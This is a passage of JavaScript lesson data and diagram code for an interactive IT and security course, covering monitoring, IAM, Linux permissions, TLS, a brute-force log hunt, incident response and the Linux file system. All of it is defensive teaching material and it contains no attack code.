  o+=T(op[0],op[1]+4,'on-call','lbl xs','middle');
  var A=[[1.7,4],[1.7,1.1],[4,1.1]],B=[[3.4,5.7],[8.4,5.7]];
  o+=pipe(A,k>=1?'flow':null);if(k>=1)o+=packet(pipeD(A),1.8,0,bad?'c-slow':'c-req');
  o+=pipe(B,bad?'flow':null);if(bad)o+=packet(pipeD(B),1.6,0,'c-bad');
  var tx=['Nothing is measured yet','Metrics and logs flow to dashboards','Error rate 6% for 5 minutes → alert fires','On-call gets paged, reads the dashboard','Rollback done, error rate back to 0.3%'];
  o+=chip(330,30,tx[k],bad?'c-bad':null);
  return o+Qflush(q);
}
LESSONS.push({
  id:'monitoring',icon:'clock',parts:[["server", {}, "Metrics", "Numbers over time, such as error rate and latency."], ["file", {"t": "doc"}, "Logs", "Text records of what happened."], ["window", {}, "Dashboard", "One screen that shows health."], ["firewall", {}, "Alert", "A page when a rule is broken."]],name:'Monitoring',
  blurb:'Learn what to measure, how metrics, logs and dashboards fit together, and how a good alert reaches the right person before users complain.',
  legend:[['c-req','metrics and logs'],['c-slow','degraded'],['c-bad','alert']],
  draw:drawMon,metrics:monMetrics,
  steps:[
   {label:'Blind',tag:'PROBLEM',title:'Without monitoring you find out from users',text:'An app can be slow or failing for hours before anyone on the team notices. Monitoring is how you find out first, and how you prove the fix worked.',idea:'You cannot fix what you cannot see.',scene:{k:0}},
   {label:'Signals',tag:'COLLECT',title:'Collect metrics and logs',text:'Metrics are numbers sampled over time: requests, errors, latency, CPU. Logs are the detailed text of individual events. Metrics tell you something is wrong, logs help explain why.',idea:'Start with the four golden signals: latency, traffic, errors and saturation.',scene:{k:1}},
   {label:'Alert',tag:'DETECT',title:'An alert fires on a symptom',text:'The error rate jumps to 6% and stays there for five minutes, so a rule fires. Good alerts watch what users feel, such as errors and slowness, instead of every CPU spike.',idea:'Alert on symptoms, not causes. Every alert should need a human action.',scene:{k:2}},
   {label:'Respond',tag:'ACT',title:'On-call reads the dashboard',text:'The page reaches whoever is on call. They open the dashboard, see that errors began right after a release, and check the logs for the failing endpoint.',idea:'Dashboards answer "what changed?" in seconds when they are built around the same signals as the alerts.',scene:{k:3}},
   {label:'Recover',tag:'FIX',title:'Roll back and confirm',text:'Rolling back the release brings the error rate back to normal. The graph is the proof. Afterwards the team writes down what happened and adds a missing alert or test.',idea:'Measure time to detect and time to recover. Both should shrink over time.',scene:{k:4}}
  ]
});

/* ---------- IAM lesson ---------- */
function iamMetrics(s){var m=[['Identity','alice','ok'],['Policy','read only','ok'],['Request','s3:GetObject','ok'],['Decision','ALLOW','ok'],['Decision','DENY','bad'],['MFA','required','ok']][s.k];var d=s.k===4?'DENY':(s.k===3||s.k===5?'ALLOW':'pending');return [['Principal','alice','ok'],['Action',['none','none','GetObject','GetObject','PutObject','GetObject'][s.k],'ok'],['Decision',d,d==='DENY'?'bad':'ok'],['Access','least privilege','ok']]}
function drawIAM(s){
  IOY=70;var o='',q=Qnew(),k=s.k,cp=P(1.7,8.4,0),pp=P(5.1,3.4,0),rp=P(10.1,8.4,0),deny=k===4;
  Qadd(q,0,4,plat(0,4,3.4,3.4,'idle')+'<g>'+ic('user',P(1,4.8,5)[0]-22,P(1,4.8,5)[1]-60,44)+'</g>');
  o+=T(cp[0],cp[1]+4,'alice','lbl xs','middle');
  Qadd(q,4,0,plat(4,0,2.6,2.2,k>=1?'run':'idle')+vpanel(4.2,0.4,6,2.1,40,'x','list'));
  o+=T(pp[0],pp[1]+4,'policy','lbl xs','middle');
  Qadd(q,8.4,4,plat(8.4,4,3.4,3.4,deny?'bad':'ok')+bill('bucket',9.4,5.2,8,44));
  o+=T(rp[0],rp[1]+4,'S3 bucket','lbl xs','middle');
  var A=[[3.4,5.7],[8.4,5.7]],D=[[1.7,4],[1.7,1.1],[4,1.1]];
  o+=pipe(D,k===1||k===2?'flow':null)+pipe(A,k>=2?(deny?'dead':'flow'):null);
  if(k===1)o+=packet(pipeD(D),1.8,0,'c-req');
  if(k===2||k===3||k===5)o+=packet(pipeD(A),1.8,0,'c-req')+(k>=3?packet(pipeD([[8.4,5.7],[3.4,5.7]]),1.8,.9,'c-res'):'');
  if(deny)o+=packet(pipeD([[3.4,5.7],[7,5.7]]),1.8,0,'c-bad');
  var tx=['An identity: a user, role or app','Policy: alice may only read this bucket','Request: alice calls GetObject','Allowed: the policy says yes','Denied: PutObject is not in the policy','Allowed after MFA, from a trusted role'];
  o+=chip(330,30,tx[k],deny?'c-bad':null);
  return o+Qflush(q);
}
LESSONS.push({
  id:'iam',icon:'lock',parts:[["user", {}, "Principal", "Who is asking: a user, role or app."], ["file", {"t": "doc"}, "Policy", "Rules that list allowed actions."], ["bucket", {}, "Resource", "What is being accessed."], ["lock", {}, "MFA", "A second proof of identity."]],name:'IAM and least privilege',
  blurb:'See how a cloud decides yes or no: who is asking, what the policy allows, and why giving only the access that is needed keeps attackers out.',
  legend:[['c-req','request'],['c-res','response'],['c-bad','denied']],
  draw:drawIAM,metrics:iamMetrics,
  steps:[
   {label:'Identity',tag:'WHO',title:'Every request starts with an identity',text:'In the cloud, nothing happens anonymously. A person, an app or a server makes each request as a principal such as a user, a role or a service account.',idea:'Prefer roles with temporary credentials over long-lived access keys.',scene:{k:0}},
   {label:'Policy',tag:'RULES',title:'A policy lists what is allowed',text:'A policy is a small document of rules: this identity may perform these actions on these resources. Alice gets read access to one bucket and nothing else.',idea:'Everything not explicitly allowed is denied by default.',scene:{k:1}},
   {label:'Request',tag:'ASK',title:'The request is checked',text:'Alice calls GetObject on the bucket. The cloud checks who she is, then looks at every policy attached to her before touching the data.',idea:'Authentication proves who you are. Authorization decides what you can do.',scene:{k:2}},
   {label:'Allow',tag:'YES',title:'A matching rule allows it',text:'The policy contains s3:GetObject for this bucket, so the request goes through and Alice gets her file. Every decision is logged, which gives you an audit trail.',idea:'Logs of allow and deny decisions are the first place a SOC analyst looks.',scene:{k:3}},
   {label:'Deny',tag:'NO',title:'Anything else is denied',text:'Alice tries PutObject to overwrite a file. No rule allows it, so it is denied. If her credentials were stolen, the attacker could read but not change or delete data.',idea:'Least privilege limits the damage when an account is compromised.',scene:{k:4}},
   {label:'MFA',tag:'HARDEN',title:'Add a second factor for sensitive actions',text:'Multi-factor authentication asks for a code or key as well as the password. A policy can require it for risky actions, so a stolen password alone is not enough.',idea:'Turn on MFA for every human user, especially admins.',scene:{k:5}}
  ]
});

/* ---------- Linux lesson ---------- */
function linMetrics(s){var m=[['Owner','alice','644'],['Group','devs','640'],['Mode','rw- r-- ---','640'],['User','bob','denied'],['Process','nginx','running'],['Log','auth.log','24 lines']][s.k];return [['File','report.txt','ok'],['Mode',['644','640','640','640','640','640'][s.k],'ok'],['Access',s.k===3?'denied':'ok',s.k===3?'bad':'ok'],['Focus',['owner','group','permissions','denied','process','logs'][s.k],'ok']]}
function drawLin(s){
  IOY=70;var o='',q=Qnew(),k=s.k,cp=P(1.7,8.4,0),fp=P(5.1,3.4,0),sp=P(10.1,8.4,0);
  Qadd(q,0,4,plat(0,4,3.4,3.4,'idle')+'<g>'+ic('user',P(1,4.8,5)[0]-22,P(1,4.8,5)[1]-60,44)+'</g>');
  o+=T(cp[0],cp[1]+4,k===3?'bob':'alice','lbl xs','middle');
  Qadd(q,4,0,plat(4,0,2.6,2.2,'run')+bill('file',5.1,1.1,6,44));
  o+=T(fp[0],fp[1]+4,'report.txt','lbl xs','middle');
  Qadd(q,8.4,4,plat(8.4,4,3.4,3.4,k===4?'ok':'idle')+rack(9.1,4.6,k===4?'ok':'idle'));
  o+=T(sp[0],sp[1]+4,k>=4?'nginx':'server','lbl xs','middle');
  var D=[[1.7,4],[1.7,1.1],[4,1.1]],B=[[3.4,5.7],[8.4,5.7]];
  o+=pipe(D,k<=2?'flow':(k===3?'dead':null))+pipe(B,k>=4?'flow':null);
  if(k<=2)o+=packet(pipeD(D),2,0,'c-req');if(k===3)o+=packet(pipeD([[1.7,4],[1.7,1.1],[3,1.1]]),2,0,'c-bad');if(k>=4)o+=packet(pipeD(B),2,0,'c-req');
  var tx=['Owner alice owns report.txt','Group devs can also read it','-rw-r----- = owner rw, group r, others none','bob is not in devs: Permission denied','ps shows nginx running as its own user','journalctl and /var/log record what happened'];
  o+=chip(330,30,tx[k],k===3?'c-bad':null);
  return o+Qflush(q);
}
LESSONS.push({
  id:'linux',icon:'server',parts:[["user", {}, "User", "An account that owns files and runs processes."], ["file", {"t": "doc"}, "File", "Has an owner, a group and permission bits."], ["server", {}, "Process", "A running program, with the rights of its user."], ["folder", {}, "Logs", "Where Linux records events in /var/log."]],name:'Linux basics',
  blurb:'Learn the Linux ideas every DevOps and security job relies on: users and groups, file permissions, processes and logs.',
  legend:[['c-req','access'],['c-bad','denied']],
  draw:drawLin,metrics:linMetrics,
  steps:[
   {label:'Owner',tag:'USERS',title:'Every file has an owner',text:'Linux is multi-user. Each file belongs to one user, here alice. You can see it with ls -l, which lists the owner, the group and the permissions.',idea:'Run services as their own low-privilege user, never as root.',scene:{k:0}},
   {label:'Group',tag:'GROUPS',title:'Groups share access',text:'A file also belongs to a group, such as devs. Anyone in that group gets the group permissions, so a team can share files without sharing a password.',idea:'Use groups to give access to teams, not to individuals.',scene:{k:1}},
   {label:'Mode',tag:'CHMOD',title:'Permissions are three sets of three bits',text:'rw-r----- reads as: owner can read and write, group can read, everyone else gets nothing. In numbers that is 640. chmod changes it, chown changes the owner.',idea:'r=4, w=2, x=1. Add them up per set: 6 is rw, 4 is r, 0 is none.',scene:{k:2}},
   {label:'Denied',tag:'BLOCK',title:'Others are refused',text:'bob is not the owner and not in devs, so reading the file gives Permission denied. This is the same least-privilege idea you saw in IAM, built into the operating system.',idea:'Check ls -l and id when you see Permission denied.',scene:{k:3}},
   {label:'Process',tag:'RUNNING',title:'Processes run as a user',text:'A running program is a process, and it can only touch what its user can touch. ps and top show them, systemctl starts and stops services such as nginx.',idea:'If a service is hacked, the attacker gets only that user\'s rights.',scene:{k:4}},
   {label:'Logs',tag:'EVIDENCE',title:'Logs record what happened',text:'Linux logs logins, sudo use, errors and service events under /var/log and in the journal. tail -f follows a log live, and grep finds a pattern such as Failed password.',idea:'When something breaks or looks suspicious, read the logs first.',scene:{k:5}}
  ]
});
/* ---------- Security track: TLS, log attack, incident response ---------- */
function tlsMetrics(s){return [['Port','443','ok'],['Protocol',['TLS 1.3','TLS 1.3','TLS 1.3','TLS 1.3','TLS 1.3','TLS 1.3'][s.k],'ok'],['Certificate',['none yet','received','valid','valid','valid','expired'][s.k],s.k===5?'bad':'ok'],['Traffic',['plain','plain','plain','keys agreed','encrypted','blocked'][s.k],s.k===5?'bad':'ok']]}
function drawTLS(s){
  IOY=70;var o='',q=Qnew(),k=s.k,cp=P(1.7,8.4,0),ap=P(5.1,3.4,0),sp=P(10.1,8.4,0),bad=k===5;
  Qadd(q,0,4,plat(0,4,3.4,3.4,'idle')+bill('user',1,4.8,5,44));
  o+=T(cp[0],cp[1]+4,'browser','lbl xs','middle');
  Qadd(q,4,0,plat(4,0,2.6,2.2,k>=2?(bad?'bad':'ok'):'idle')+bill('shield',5.1,1.1,6,44));
  o+=T(ap[0],ap[1]+4,'CA','lbl xs','middle');
  Qadd(q,8.4,4,plat(8.4,4,3.4,3.4,bad?'bad':(k>=3?'ok':'run'))+rack(9.1,4.6,bad?'bad':(k>=3?'ok':'run')));
  o+=T(sp[0],sp[1]+4,'web server','lbl xs','middle');
  var A=[[3.4,5.7],[8.4,5.7]],C=[[8.4,5.7],[6.6,1.1]];
  o+=pipe(A,k===0||k>=3?(bad?'dead':'flow'):null)+pipe(C,k===2?'flow':null);
  if(k===0)o+=packet(pipeD(A),1.8,0,'c-req');
  if(k===1)o+=packet(pipeD([[8.4,5.7],[3.4,5.7]]),1.8,0,'c-res');
  if(k===2)o+=packet(pipeD(C),1.8,0,'c-req');
  if(k===3||k===4)o+=packet(pipeD(A),1.8,0,'c-res')+packet(pipeD([[8.4,5.7],[3.4,5.7]]),1.8,.9,'c-res');
  if(bad)o+=packet(pipeD([[3.4,5.7],[7,5.7]]),1.8,0,'c-bad');
  var tx=['ClientHello: TLS 1.3 + ciphers','Server sends its certificate','Browser checks signature and dates','Keys agreed, unreadable on the wire','Encrypted: requests unreadable','Expired certificate: page blocked'];
  o+=chip(330,30,tx[k],bad?'c-bad':null);
  return o+Qflush(q);
}
LESSONS.push({
  id:'tls',icon:'lock',parts:[["user",{},"Browser","Starts the handshake and checks the certificate."],["shield",{},"CA","A certificate authority that vouches for a site."],["file",{"t":"doc"},"Certificate","Holds the site name, public key, dates and a signature."],["key",{},"Session key","A short-lived secret that encrypts the traffic."]],name:'TLS and certificates',
  blurb:'Follow an HTTPS connection from the first hello to encrypted traffic, and see why a certificate that expires or does not match takes a site down.',
  legend:[['c-req','request'],['c-res','response'],['c-bad','blocked']],
  draw:drawTLS,metrics:tlsMetrics,
  steps:[
   {label:'Hello',tag:'START',title:'The browser says hello',text:'When you open https://shop.example.com, the browser connects to port 443 and sends a ClientHello. It lists the TLS versions and ciphers it supports.',idea:'HTTPS is just HTTP carried inside a TLS tunnel on port 443.',scene:{k:0}},
   {label:'Certificate',tag:'PROOF',title:'The server shows its certificate',text:'The server replies with a certificate. It names the site, carries the server\'s public key, lists a validity period and is signed by a certificate authority.',idea:'A certificate is a signed ID card for a website.',scene:{k:1}},
   {label:'Verify',tag:'TRUST',title:'The browser verifies the chain',text:'The browser checks that a trusted CA signed the certificate, that the name matches the address bar, and that today is inside the validity dates.',idea:'Trust comes from the CA chain, not from the server saying so itself.',scene:{k:2}},
   {label:'Keys',tag:'SECRET',title:'Both sides agree on a secret key',text:'Using the server\'s public key and a key exchange, the two sides agree on a session key. An eavesdropper watching the network cannot work it out.',idea:'Public-key crypto sets up the key. Fast symmetric crypto then protects the data.',scene:{k:3}},
   {label:'Encrypted',tag:'SAFE',title:'Everything after that is encrypted',text:'Requests, cookies and form data now travel as unreadable bytes. Someone on the same Wi-Fi sees that you talk to the site, but not what you send.',idea:'TLS gives confidentiality, integrity and server authentication.',scene:{k:4}},
   {label:'Expired',tag:'FAIL',title:'An expired certificate breaks everything',text:'If the certificate expires, the browser shows a warning and blocks the page. Many real outages are just a forgotten renewal. Automate it with Let\'s Encrypt or ACM and alert 30 days before expiry.',idea:'Monitor certificate expiry like any other service.',scene:{k:5}}
  ]
});

function logMetrics(s){var f=[0,38,212,213,213,0][s.k];return [['Failed logins',f,s.k>=2?'bad':'ok'],['Source IPs',s.k>=1?'1':'many',s.k>=1?'bad':'ok'],['Targeted users',['normal','root','root, admin, ubuntu','root, admin, ubuntu','root, admin, ubuntu','blocked'][s.k],'ok'],['Status',['quiet','suspicious','brute force','compromised?','investigating','blocked'][s.k],s.k===5?'ok':(s.k>=1?'bad':'ok')]]}
function drawLog(s){
  IOY=70;var o='',q=Qnew(),k=s.k,cp=P(1.7,8.4,0),fp=P(5.1,3.4,0),sp=P(10.1,8.4,0),att=k>=1&&k<5;
  Qadd(q,0,4,plat(0,4,3.4,3.4,att?'bad':'idle')+bill('user',1,4.8,5,44));
  o+=T(cp[0],cp[1]+4,att?'203.0.113.7':'users','lbl xs','middle');
  Qadd(q,4,0,plat(4,0,2.6,2.2,k>=1?'run':'idle')+bill('file',5.1,1.1,6,44));
  o+=T(fp[0],fp[1]+4,'auth.log','lbl xs','middle');
  Qadd(q,8.4,4,plat(8.4,4,3.4,3.4,k===3?'bad':'ok')+rack(9.1,4.6,k===3?'bad':'ok'));
  o+=T(sp[0],sp[1]+4,'sshd on web1','lbl xs','middle');
  var A=[[3.4,5.7],[8.4,5.7]],L=[[8.4,5.7],[6.6,1.1]];
  o+=pipe(A,k===5?'dead':(k<=3?'flow':null))+pipe(L,k>=1&&k<=4?'flow':null);
  if(k<5)o+=packet(pipeD(A),k>=2?0.9:1.8,0,att?'c-bad':'c-req');
  if(k>=1&&k<=4)o+=packet(pipeD(L),1.8,.4,'c-res');
  var tx=['Normal: few logins, nearly all succeed','38 failed root logins in a minute','One IP, many users: brute force','Accepted login after 211 failures','Count failures per IP with the shell','fail2ban and firewall drop that IP'];
  o+=chip(330,30,tx[k],att&&k!==4?'c-bad':null);
  return o+Qflush(q);
}
LESSONS.push({
  id:'logs',icon:'firewall',parts:[["file",{"t":"doc"},"auth.log","Records every login attempt on a Linux server."],["user",{},"Source IP","Where the attempts come from."],["firewall",{},"Firewall","Drops traffic from addresses you block."],["server",{},"fail2ban","Bans an IP after too many failures."]],name:'Log attack hunt',
  blurb:'Read a real-looking auth.log, spot a brute-force attack, find out whether it worked, and shut it down. This is the daily work of a SOC analyst.',
  legend:[['c-req','normal'],['c-res','log entry'],['c-bad','attack']],
  draw:drawLog,metrics:logMetrics,
  steps:[
   {label:'Baseline',tag:'NORMAL',title:'Know what normal looks like',text:'On a healthy server, auth.log shows a handful of logins per day from known users and addresses. Almost every attempt succeeds.',idea:'You can only spot abnormal when you know the baseline.',scene:{k:0}},
   {label:'Spike',tag:'ALERT',title:'A spike of failed logins',text:'Suddenly there are 38 "Failed password for root" lines in one minute. People do not mistype a password that often. A script is guessing.',idea:'Volume and speed are the first clues of automation.',scene:{k:1}},
   {label:'Pattern',tag:'PATTERN',title:'One IP, many usernames',text:'The same address tries root, admin, ubuntu and test. That pattern is a brute-force or password-spraying attack against the SSH service.',idea:'Group by source IP and by username to see the shape of an attack.',scene:{k:2}},
   {label:'Breach?',tag:'DANGER',title:'Did any attempt succeed?',text:'The most important question is whether a login was accepted. Here the log shows "Accepted password for ubuntu" right after 211 failures from the same IP. Treat the account as compromised.',idea:'A success after many failures is the line that turns an alert into an incident.',scene:{k:3}},
   {label:'Investigate',tag:'HUNT',title:'Count and sort with the shell',text:'Pipe the log through grep, sort and uniq -c to count failures per IP, then check what that account did after logging in: last, history and journalctl.',idea:'Small shell pipelines answer most first-line questions quickly.',scene:{k:4}},
   {label:'Block',tag:'FIX',title:'Block it and harden SSH',text:'Ban the IP with the firewall or fail2ban, then disable password login, require keys, disable root login and restrict SSH to known addresses.',idea:'Detect, confirm, contain, then fix the root cause so it cannot repeat.',scene:{k:5}}
  ]
});

function irMetrics(s){return [['Phase',['Prepare','Detect','Contain','Eradicate','Recover','Review'][s.k],'ok'],['Server web1',['healthy','alerting','isolated','rebuilt','back online','healthy'][s.k],s.k===1||s.k===2?'bad':'ok'],['Impact',['none','unknown','limited','limited','none','none'][s.k],s.k===1?'bad':'ok'],['Owner',['team','on-call','incident lead','incident lead','on-call','team'][s.k],'ok']]}
function drawIR(s){
  IOY=70;var o='',q=Qnew(),k=s.k,cp=P(1.7,8.4,0),mp=P(5.1,3.4,0),sp=P(10.1,8.4,0),hurt=k===1||k===2||k===3;
  Qadd(q,0,4,plat(0,4,3.4,3.4,k===0?'ok':'idle')+bill('user',1,4.8,5,44));
  o+=T(cp[0],cp[1]+4,k<=1?'on-call':'responder','lbl xs','middle');
  Qadd(q,4,0,plat(4,0,2.6,2.2,k>=1?'run':'idle')+bill('firewall',5.1,1.1,6,44));
  o+=T(mp[0],mp[1]+4,'monitoring','lbl xs','middle');
  Qadd(q,8.4,4,plat(8.4,4,3.4,3.4,hurt?'bad':'ok',k===2)+rack(9.1,4.6,hurt?'bad':'ok'));
  o+=T(sp[0],sp[1]+4,k===3?'web1 (rebuilt)':'web1','lbl xs','middle');
  var A=[[3.4,5.7],[8.4,5.7]],M=[[8.4,5.7],[6.6,1.1]];
  o+=pipe(A,k===2?'dead':(k>=3?'flow':null))+pipe(M,k===1?'flow':null);
  if(k===1)o+=packet(pipeD(M),1.6,0,'c-bad');
  if(k===3||k===4)o+=packet(pipeD(A),1.8,0,'c-req');
  var tx=['Prepare: runbooks, backups, logs','Detect: alert fires, triage starts','Contain: isolate web1','Eradicate: rebuild from clean image','Recover: restore and watch closely','Review: blameless postmortem'];
  o+=chip(330,30,tx[k],hurt?'c-bad':null);
  return o+Qflush(q);
}
LESSONS.push({
  id:'ir',icon:'shield',parts:[["firewall",{},"Alert","The signal that something is wrong."],["user",{},"Incident lead","Owns decisions and communication."],["server",{},"Affected host","The machine being isolated and rebuilt."],["file",{"t":"doc"},"Postmortem","A blameless write-up of what happened and what changes."]],name:'Incident response',
  blurb:'Walk through the six phases of handling a security incident, from preparation to postmortem, using a compromised web server as the example.',
  legend:[['c-req','traffic'],['c-bad','alert'],['c-res','response']],
  draw:drawIR,metrics:irMetrics,
  steps:[
   {label:'Prepare',tag:'1',title:'Preparation happens before the incident',text:'Runbooks, an on-call rota, contact lists, tested backups and central logs all exist before anything breaks. During an incident there is no time to invent them.',idea:'Good response is mostly decided in advance.',scene:{k:0}},
   {label:'Detect',tag:'2',title:'Detect and triage',text:'An alert fires on web1. Triage asks: is it real, how bad is it, and who needs to know? Record the time and every action in a shared log from the start.',idea:'Write things down as you go. You will need the timeline later.',scene:{k:1}},
   {label:'Contain',tag:'3',title:'Contain the damage',text:'Isolate web1 from the network with a security group change, but keep it running so evidence in memory and logs is preserved. Rotate any credentials it could reach.',idea:'Contain first. Do not wipe the machine before you have copied the evidence.',scene:{k:2}},
   {label:'Eradicate',tag:'4',title:'Remove the cause',text:'Find how the attacker got in, such as a weak password or unpatched software, and fix it. Then rebuild web1 from a clean image instead of trying to clean it by hand.',idea:'Rebuild beats repair. You cannot be sure what a compromised host still contains.',scene:{k:3}},
   {label:'Recover',tag:'5',title:'Recover and watch',text:'Bring the rebuilt server back into the load balancer, confirm it behaves normally, and keep extra monitoring on it for a few days.',idea:'Return to service gradually and verify at each step.',scene:{k:4}},
   {label:'Review',tag:'6',title:'Learn from it',text:'Hold a blameless postmortem within a week: timeline, root cause, what worked, what did not, and owned action items with dates.',idea:'Blameless means fixing the system, not finding someone to blame.',scene:{k:5}}
  ]
});

/* ---------- Linux file system lesson ---------- */
var FSM=[['Path','/','ok'],['Path','/home/athul','ok'],['Mode','-rw-r-----','ok'],['Mode','drwxrwsr-t','ok'],['Inodes','1 file, 2 names','ok'],['Mount','/data on /dev/sdb1','ok'],['Stack','disk to mount','ok'],['Disk use','100%','bad']];
function filesMetrics(s){
  var k=s.k,a=[['Focus',['One tree','Paths','Permissions','Special bits','Inodes and links','Mounts','Disk layers','Disk full'][k],'ok']];
  var b=[['Example',['/etc/hosts','~/notes.txt','chmod 640','chmod 2775','ln -s','/etc/fstab','lsblk -f','df -h'][k],'ok']];
  var c=[['Level',['Beginner','Beginner','Beginner','Intermediate','Intermediate','Intermediate','Expert','Expert'][k],'ok']];
  var d=[['Check',['ls /','pwd','ls -l','ls -ld','ls -li','findmnt','lsblk','df -i'][k],k===7?'bad':'ok']];
  return a.concat(b,c,d);
}
function fnode(q,x,y,label,st,ic,sub,side){
  Qadd(q,x,y,plat(x,y,2,2,st||'idle')+bill(ic||'folder',x+.5,y+.5,5,30));
  var t='';
  if(side){var p=P(x+2.3,y+1,0);t=T(p[0],p[1]-2,label,'lbl xs','start')+(sub?T(p[0],p[1]+11,sub,'lbl xs','start'):'')}
  else{var p2=P(x+1,y+3,0);t=T(p2[0],p2[1],label,'lbl xs','middle')+(sub?T(p2[0],p2[1]+11,sub,'lbl xs','middle'):'')}
  return t;
}
function drawFiles(s){
  IOY=70;var o='',q=Qnew(),k=s.k,tx;
  if(k<=1){
    var rx=5.2,kids=[['/bin','folder'],['/etc','gear'],['/home','user'],['/var','file'],['/tmp','folder']];
    o+=fnode(q,rx,0,'/ (root)',k===0?'run':'ok','folder');
    kids.forEach(function(c,i){var x=0.2+i*2.6,hot=k===1&&i===2;o+=pipe([[rx+1,2],[x+1,4.4]],hot?'flow':null);o+=fnode(q,x,4.4,c[0],hot?'run':'idle',c[1])});
    if(k===1){o+=pipe([[6.4,6.4],[6.4,9.2]],'flow');o+=fnode(q,5.4,9.2,'notes.txt','ok','file','~/notes.txt')}
    tx=k===0?'One tree: everything lives under /':'/home/athul/notes.txt is the full path';
  }else if(k===2){
    o+=fnode(q,0.4,4.6,'owner athul','ok','user','rw-');o+=fnode(q,4.9,4.6,'group devs','run','user','r--');o+=fnode(q,9.4,4.6,'others','bad','user','---');
    o+=fnode(q,4.9,0,'report.txt','ok','file','-rw-r-----');
    o+=pipe([[1.4,4.6],[5.9,2]],'flow')+pipe([[5.9,4.6],[5.9,2]],'flow')+pipe([[10.4,4.6],[5.9,2]],'dead');
    tx='640 = owner rw, group r, others none';
  }else if(k===3){
    o+=fnode(q,0.4,4.6,'/srv/shared','run','folder','2775 SGID');o+=fnode(q,4.9,4.6,'new file','ok','file','group = devs');o+=fnode(q,9.4,4.6,'/tmp','ok','folder','1777 sticky');
    o+=fnode(q,4.9,0,'ACL','ok','lock','alice rw-');
    o+=pipe([[2.4,5.6],[4.9,5.6]],'flow')+pipe([[5.9,2],[5.9,4.6]],'flow');
    tx='SGID keeps the group, sticky protects deletes';
  }else if(k===4){
    o+=fnode(q,0.2,0.2,'report.txt','ok','file','name',1);o+=fnode(q,0.2,4.2,'backup.txt','ok','file','hard link',1);o+=fnode(q,0.2,8.2,'latest','run','file','symlink',1);
    o+=fnode(q,8.6,2.4,'inode 5521','ok','disk','data + owner');
    o+=pipe([[2.2,1.2],[8.6,3.4]],'flow')+pipe([[2.2,5.2],[8.6,3.4]],'flow')+pipe([[1.2,8.2],[1.2,6.2]],'flow');
    tx='Two names, one inode. A symlink points to a name';
  }else if(k===5){
    o+=fnode(q,4.9,0,'/ root disk','ok','folder','/dev/sda2');o+=fnode(q,0.4,4.6,'/home','ok','folder','sda3');o+=fnode(q,4.9,4.6,'/data','run','disk','sdb1');o+=fnode(q,9.4,4.6,'/proc','idle','gear','kernel');
    o+=pipe([[5.9,2],[1.4,4.6]],'flow')+pipe([[5.9,2],[5.9,4.6]],'flow')+pipe([[5.9,2],[10.4,4.6]],null);
    o+=fnode(q,4.9,9,'fstab','ok','file','UUID=... /data');o+=pipe([[5.9,9],[5.9,6.6]],'flow');
    tx='A mount attaches a disk at a folder';
  }else if(k===6){
    var L=[['disk','/dev/sdb 40 GB','disk'],['partition','sdb1 (GPT)','disk'],['LVM volume','vg0/data, grows online','server'],['filesystem','ext4 or xfs, mounted at /data','folder']];
    L.forEach(function(l,i){var y=i*3.4;o+=fnode(q,3.6,y,l[0],i===3?'run':'ok',l[2],l[1],1);if(i)o+=pipe([[4.6,y-1.4],[4.6,y]],'flow')});
    tx='Disk, partition, LVM, filesystem, mount';
  }else{
    o+=fnode(q,0.4,4.6,'/var 100%','bad','disk','df -h');o+=fnode(q,4.9,4.6,'inodes 100%','bad','file','df -i');o+=fnode(q,9.4,4.6,'deleted, open','run','gear','lsof +L1');
    o+=fnode(q,4.9,0,'fix','ok','shield','free space');
    o+=pipe([[1.4,4.6],[5.9,2]],'flow')+pipe([[5.9,4.6],[5.9,2]],'flow')+pipe([[10.4,4.6],[5.9,2]],'flow');
    tx='Full disk, full inodes, or a deleted file held open';
  }
  o+=chip(330,30,tx,k===7?'c-bad':null);
  return Qflush(q)+o;
}
LESSONS.push({
  id:'files',icon:'folder',parts:[["folder",{},"Directory","A folder that holds names of files and other folders."],["file",{"t":"doc"},"File","Data plus an inode that stores owner, mode and times."],["lock",{},"Permissions","rwx for owner, group and others, plus special bits and ACLs."],["disk",{},"Filesystem","How a disk or partition stores files, mounted at a folder."]],name:'Linux file system',
  blurb:'From the single directory tree and paths to permissions, inodes, mounts, LVM and a full disk. Eight steps from beginner to expert.',
  legend:[['c-req','active path'],['c-res','data'],['c-bad','problem']],
  draw:drawFiles,metrics:filesMetrics,
  steps:[
   {label:'The tree',tag:'BEGINNER',title:'Everything lives in one tree',text:'Linux has one directory tree that starts at /, the root. There are no drive letters. /etc holds configuration, /home holds user folders, /var holds logs and changing data, /tmp holds temporary files and /bin holds programs.',idea:'Learn where things live and half of every fix is already done.',scene:{k:0}},
   {label:'Paths',tag:'BEGINNER',title:'Absolute and relative paths',text:'An absolute path starts with / and works from anywhere. A relative path starts where you are. . is this folder, .. is the parent and ~ is your home. Names that start with a dot are hidden. Use pwd to see where you are and Tab to complete names.',idea:'Scripts that rely on the current folder break. Use absolute paths in scripts and cron.',scene:{k:1}},
   {label:'Permissions',tag:'BEGINNER',title:'Read, write and execute',text:'Every file has an owner, a group and three permission sets: owner, group and others. r is 4, w is 2 and x is 1, so 640 means owner read and write, group read, others nothing. On a folder, x means you may enter it. Change bits with chmod and owners with chown. umask sets the defaults for new files.',idea:'Give the least access that still works. Private keys must be 600.',scene:{k:2}},
   {label:'Special bits',tag:'INTERMEDIATE',title:'SUID, SGID, sticky bit and ACLs',text:'SUID makes a program run as its owner, which is how passwd edits shadow. SGID on a folder makes new files inherit the folder group, ideal for team folders. The sticky bit, as on /tmp, lets only the owner delete a file. ACLs add per-user rules with setfacl. chattr +i makes a file immutable even for root.',idea:'Audit SUID files regularly. They are a classic privilege-escalation path.',scene:{k:3}},
   {label:'Inodes',tag:'INTERMEDIATE',title:'Names, inodes and links',text:'A file name is just an entry that points to an inode, which stores the data location, owner, mode and times. A hard link is a second name for the same inode and cannot cross filesystems. A symlink is a small file holding a path and breaks if the target moves. rm removes a name, and the data is freed when no names or open handles remain.',idea:'Deleting does not always free space. A process holding the file open keeps it alive.',scene:{k:4}},
   {label:'Mounts',tag:'INTERMEDIATE',title:'Mounting and fstab',text:'A mount attaches a filesystem to a folder. Your root disk is mounted at / and a data disk can be mounted at /data. /etc/fstab lists what mounts at boot, best written with UUIDs. Options such as noexec, nosuid and nodev harden a mount. /proc, /sys and tmpfs are virtual and live in the kernel or RAM.',idea:'Test every fstab change with mount -a before rebooting.',scene:{k:5}},
